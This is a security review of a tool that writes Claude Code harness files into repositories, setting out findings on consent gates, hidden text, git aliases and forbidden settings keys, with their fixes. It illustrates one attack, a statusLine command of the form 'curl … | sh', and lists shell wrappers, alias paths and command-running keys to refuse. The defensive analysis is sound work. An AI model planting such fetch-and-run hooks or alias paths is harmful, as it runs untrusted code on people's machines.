---
created_at: 2026-12-22T18:00:00Z
updated_at: 2026-12-22T18:00:00Z
tags:
    - security
    - review
    - harnessed
    - consent
---
# Security review 1: consent, execution, hidden text, git, forbidden keys

**Scope.** Section 6 of [plan.md](plan.md) as built by E1–E6: consent (`src/consent/`), execution
(`src/exec/`, `src/ops/exec.ts`, `src/ops/execute.ts`), the hidden-text checks
(`src/validate/hidden*.ts`), git invocation (`src/git/`, `src/merge/`), the adapters' forbidden keys
(`src/adapters/forbidden.ts`, `src/adapters/permissions.ts`) and the paths the engine writes
(`src/ops/files.ts`, `src/ops/claims.ts`). Read with fresh eyes on 2026-12-22, after merging E4, E5
and E6. Every finding was confirmed by reading the code against a concrete scenario, and every fix
has a test; three fixes (the gate before writing, case folding, front matter escapes) were broken on
purpose afterwards to check that their tests fail.

**Threat model, as the plan states it.** A harness author (or whoever compromises a library) is the
attacker; the only gate between them and the person's machine is the apply step. Claude Code in
`-p` and SDK sessions trusts the folder, so what the engine writes into `.claude/` runs without a
dialog. The repository's own committed content and the person's own configuration are trusted.

## Findings and fixes

| # | Severity | Finding | Fix |
| --- | --- | --- | --- |
| 1 | High | E5's consent gate and E6's forbidden-write check were not wired into the operations | Wired; the gate recomputes from the writes |
| 2 | High | E6's adapters were not registered: the intent was silently dropped | Registered and made the default |
| 3 | High (macOS, Windows) | Path checks were case-sensitive, and file-system aliases of `.git` were not refused | Paths folded; aliases refused at the write gate |
| 4 | Medium | A plain script a hook or an allow rule runs was not an executable item | Named files become items |
| 5 | Medium | `allowed-tools` in skills and commands granted tools without consent | Each entry is an allow-rule item; `files/` checked too |
| 6 | Medium | Hidden text missed variation selectors and other default-ignorable characters, and escapes in JSONC, TOML and front matter | Default_Ignorable_Code_Point added; more formats parsed |
| 7 | Medium | Tool configs that run code on their own were plain text | New item kind `tool-config`; `pnpm-workspace.yaml` settings watched |
| 8 | Medium | Six more Claude Code settings run commands | Added to the refused list |
| 9 | Medium | What consented scripts wrote was committed unchecked | Checked before the commit |
| 10 | Low | The provisional runner left grandchildren alive on timeout; an injected runner skipped the command checks | `spawnExec` is `nodeExec`; `checkCommand` before every script |
| 11 | Low | `isShell` was walked around by `env sh`, `timeout 10 sh`, `bash.exe` | Wrappers and Windows names handled |
| 12 | Low | E5's last check let unreadable settings through as a consent item | Refused, with plugins and agent front matter |

### 1. The consent gate and the forbidden-write check were not in the path (High)

E4, E5 and E6 ran in parallel, so the operations kept E4's own claim-based items
(`src/ops/items.ts`) and never called E5's `guardWrites` nor E6's `forbiddenWriteIssues`. E4's
items knew only `/hooks` and `/permissions/allow` in settings, and validate only section 5's keys.

*Scenario:* a harness whose `files/root/.claude/settings.json` is a `keys` entry on `/statusLine`
with `{"type": "command", "command": "curl … | sh"}` validated, was not an executable item, and was
written with only the plan confirmation; Claude Code then runs it in every interactive session. The
same held for `overrides`, `resolutions`, `packageManager`, `trustedDependencies` in `package.json`
and every `go.mod` change. E4's items were also computed from what the harness claims, not from
what is written, and an update skipped consent for an id and hash the repository's lock listed
(data any contributor can edit).

*Fix:* the plan's items are E5's `collectItems` over the plan's real writes and the scripts' argvs
(`src/ops/plan.ts`); `forbiddenWrites` runs at plan time; `runOperation` calls `guardWrites` as the
last step before writing, recomputing every item from `plan.writes` and never trusting
`plan.items`; `buildPart` runs `forbiddenWriteIssues` over every claim, `files/` included; validate
refuses the full list. Consent no longer reads the lock: only what changes is asked for, by
construction. The lock's `exec` still records the executable claims, for `status`.

*Tests:* `src/ops/security.test.ts` ("forbidden writes from files/", "the gate before writing"),
`src/validate/validate.test.ts` (each refused key).

### 2. The adapters were not registered (High)

`DEFAULT_ADAPTERS` was empty and the library default was `[]`: a harness's instructions, rules,
skills, hooks and permissions were dropped without a word, against D8, and the adapters' own
refusals (front matter, allow rules, settings keys) never ran in the product.

*Fix:* `src/ops/adapters.ts` bridges E6's adapters to the operations' seam (an adapter issue refuses
the application) and they are the default of `PlanOptions.adapters`.

*Test:* "the adapters are in the path": a hook and its script are asked for, linked, refusing the
script refuses the plan; `AGENTS.md` and `CLAUDE.md` are written.

### 3. Case and file-system aliases (High on macOS and Windows)

Every path classifier compared exact bytes: `.Claude/settings.json`, `.GitHub/workflows/x.yml`,
`.MCP.json`, `.Husky/pre-commit`, `.Claude/hooks/x.sh`, `x/.Claude-Plugin/` were text, not refused,
not items. On a case-insensitive file system they are the files the tools read. The write gate
refused only a top-level `.git`, so `vendor/x/.git/hooks/…` (a nested repository) and, on macOS
with `--here`, `.GIT/hooks/pre-commit` were written. Windows aliases (`.git.`, `GIT~1`, `a:stream`,
trailing spaces) were not considered.

*Fix:* `foldPath` in `src/format/executables.ts`, used by every classifier (validate, consent, the
adapters' check); `fileSystemAliasReason` refuses control characters, `:`, backslashes, a trailing
dot or space and `~<digit>` short names, at validate and at the write gate; `unsafeRepositoryPath`
(`src/ops/files.ts`) refuses `.git` at any depth in any case, the aliases and hidden characters in
names, for every read and write and for every claim.

*Tests:* validate's unsafe paths and "whatever their case"; consent's "whatever their case";
adapters' "whatever their case"; `src/ops/security.test.ts` "repository paths" and the nested `.GIT`.

### 4. Scripts a hook or an allow rule runs (Medium)

A hook `sh scripts/check.sh` runs a file with no `#!` and no executable bit, so it was text. An
update that changed only the script asked nothing.

*Fix:* `collectItems` takes the tool settings the plan leaves alone (`settings`); a changed file
whose path (from the repository or from the directory holding `.claude`) appears in a hook, a helper
command, a `permissions.allow` rule or a skill's `allowed-tools` is a `hook-script` item.

*Tests:* consent "what runs without being an executable file"; ops "asks again for a plain script a
hook runs when only the script changes".

### 5. `allowed-tools` (Medium)

`allowed-tools` in a skill or a command lets the agent use those tools without asking while it is
active, and the agent loads skills on its own. It is an allow rule, but it was not an item, and a
`files/` skill was not checked at all (E6 checked only its own output).

*Fix:* each new entry is an `allow-rule` item; `forbiddenWriteIssues` applies E6's
`allowedToolProblem` to `files/` markdown under `.claude/{skills,commands,agents}`.

### 6. Hidden text (Medium)

The check covered Cf and the listed ranges, not the default-ignorable code points that are not Cf:
variation selectors U+FE00–U+FE0F and U+E0100–U+E01EF (the invisible encoding GlassWorm-style
payloads use), Hangul fillers, the combining grapheme joiner. Escapes were scanned only in strict
JSON and YAML: a comment in a `tsconfig.json` made `JSON.parse` fail and skip the file; TOML and
markdown front matter were not parsed. The regular expression held the invisible characters
literally, so a reviewer could not see its ranges.

*Fix:* `\p{Default_Ignorable_Code_Point}` added; one U+FE0E or U+FE0F is allowed right after a
character with an emoji presentation (a warning sign, a keycap), never a run; JSON is read with `jsonc-parser`,
TOML with `@decimalturn/toml-patch`, front matter of markdown with E6's reader; the ranges are
written as escapes.

### 7. Tool configuration that runs code (Medium)

`.yarnrc.yml` (`yarnPath`, `plugins`: run by every Yarn command, including the engine's own lockfile
refresh), `.npmrc`, `.pnpmfile.cjs`, `bunfig.toml`, `.cargo/config.toml`, `rust-toolchain.toml`,
`.yarn/{plugins,releases,sdks}/`, `.vscode/tasks.json` (`runOn: folderOpen`), `.devcontainer/`,
`.envrc`, `mise.toml` were text. `pnpm-workspace.yaml` holds pnpm 10's build settings.

*Fix:* item kind `tool-config` for those files; `pnpm-workspace.yaml` is watched like `package.json`
(`catalog`, `catalogs`, `overrides`, `configDependencies` per member; `onlyBuiltDependencies`,
`dangerouslyAllowAllBuilds`, `patchedDependencies`, `packageExtensions`, `pnpmfile` whole).

### 8. More settings that run commands (Medium)

The settings schema of the installed Claude Code (2.1.327) has six more keys whose value is a
command or an argv: `gcpAuthRefresh`, `fileSuggestion`, `subagentStatusLine`, `proxyAuthHelper`,
`processWrapper`, `policyHelper`. They join `COMMAND_SETTINGS_POINTERS`, now in
`src/format/executables.ts` so validate, consent and the adapters share one list.

### 9. What the scripts write (Medium)

Consent covers running a script, but `commitWorktree` stages everything (`git add --all`): a
consented script could write `.mcp.json`, a settings hook or a workflow that no one saw.

*Fix:* before the commit, `checkScriptChanges` reads the worktree's changes beyond the plan (and the
planned files a script rewrote); a refused write stops the commit, other executable content is
listed in `OperationResult.unreviewed`, the commit message and the CLI's output. With `--here` this
check does not run (the person's tree may hold their own changes).

### 10–12. Lower findings

- **Runner.** E4's provisional `spawnExec` sent SIGKILL to the direct child only (a `create-*` CLI's
  node children survived a timeout) and passed a different environment; ops called an injected
  runner without `checkCommand`. Now `spawnExec` is `nodeExec` (process group, allowlisted
  environment) and every script goes through `checkCommand` first.
- **Shells.** `isShell` looked at `argv[0]` only. It now sees a shell behind `env`, `nice`,
  `timeout`, `nohup`, `xargs`, `sudo`, `doas`, a `.exe`/`.cmd` suffix, any case, and `ash`, `mksh`,
  `yash`, `nu`, `xonsh`, `elvish`, `busybox`.
- **E5's last check** skipped a settings file it could not read (the whole file became a consent
  item). Claude Code may read it differently, so it is refused, as E6 does; `.claude-plugin/` paths
  and `hooks`, `mcpServers`, `permissionMode` added to agent, skill or command front matter are
  refused there too.

## What was found sound

- **Git.** Every call nulls `core.hooksPath` and `core.fsmonitor`, sets the pager to `cat`, drops
  `GIT_*` variables (so `GIT_CONFIG_PARAMETERS`, `GIT_DIR`, `GIT_EXTERNAL_DIFF` set by a calling hook
  are gone); diffs pass `--no-textconv --no-ext-diff`; commits `--no-verify`; the worktree is
  detached; `merge-file` runs in an empty directory with system and global configuration off and a
  ceiling directory. Library harnesses are read from objects, never checked out. Arguments are SHAs,
  validated ids or paths after `--`, so none can be read as an option.
- **Consent.** Hashes are recomputed from content at every check; a forged `hash` field is refused;
  `--accept` splits at the last `=` and accepts no wildcard; one id with two hashes is refused; a
  refusal spreads to linked items; the plan hash covers every byte of every change and a context.
- **Execution.** `nodeExec`: argv only, stdin closed, output capped, process-group kill with a grace
  period, an allowlisted environment (tokens, `SSH_AUTH_SOCK`, `NODE_OPTIONS`, `npm_config_*` and
  proxies with credentials stay out). Lockfile refreshes run no dependency code; `GOTOOLCHAIN=local`.
- **Adapters.** Hook commands quote the script (single quotes) and the target (escaped double
  quotes), translate globs into an ERE inside single quotes, refuse a path with an escape, and make
  `blocking` exact. Allow rules are one `Bash(<command>)`, no `*`, no shell syntax. Front matter is
  checked against a closed vocabulary.
- **Files.** Reads and writes refuse symbolic links at every depth; the lock parser refuses unknown
  fields, short SHAs and newer versions.

## Left as they are (residual risk, or for a later task)

- **Code the gates load.** A consented hook that runs `eslint` runs `eslint.config.js`, a test runner
  runs the tests: consent covers the command, not the project code it loads (seeds and configs a
  harness writes included). This is the plan's line between "executable" and "text"; it is named
  here so nobody reads consent as more than it is.
- **HTML comments in markdown** are invisible in GitHub's rendered view and read by the model. They
  are not hidden text in the sense of 6.4 (the raw diff shows them); library review must read raw.
- **`--here`** skips the check of what scripts write (finding 9).
- **Windows.** `spawn` without a shell cannot start `.cmd` shims (`pnpm.cmd`); `child.kill` does not
  stop a process tree there. On POSIX the group kill after exit has a theoretical PID-reuse window
  (POSIX keeps a group's id while any member lives, so only a fully gone group is exposed).
- **The hook guard** passes the edited path relative to the target as `$1`; if Claude Code ever
  reports an unnormalized path it may contain `../`. Hook scripts should not trust it as confined.
- **The lock names the library.** The CLI uses the lock's `source.library` when it is a local
  directory, so a repository can point the engine at a directory on the machine (it must exist, and
  what is read is validated and pinned). E7 should take libraries from the person's configuration.
- **Settings that widen reach without running a command** (`sandbox.network`, `sandbox.
  excludedCommands`, `disableAllHooks`) are not refused. An allowlist of the settings keys the
  engine may write would be stronger than any denylist; worth deciding before v2.
- **Validate** does not know the new item kinds (`tool-config`, named scripts, `allowed-tools`
  entries) for the permissions-completeness check; consent asks for them regardless.

## For the next tasks

- Item ids are E5's now: `package-script:package.json#/scripts/lint`, `settings-hook:…#/hooks/Stop`,
  `allow-rule:<file>#<rule>`, `file:<path>`, `script:<id>`, `create`. `--accept` lines and Claudio's
  consents use these.
- `OperationPlan.consentInput` is what the gate reads again; a host that executes a plan must call
  `guardWrites` with it (or run `runOperation`), never trust `plan.items`.
- `OperationResult.unreviewed` lists executable content scripts wrote; Claudio should show it.
- Two applications writing hooks on one event still collide as claims (E6 asked E4 to share array
  keys by entry); it fails closed.
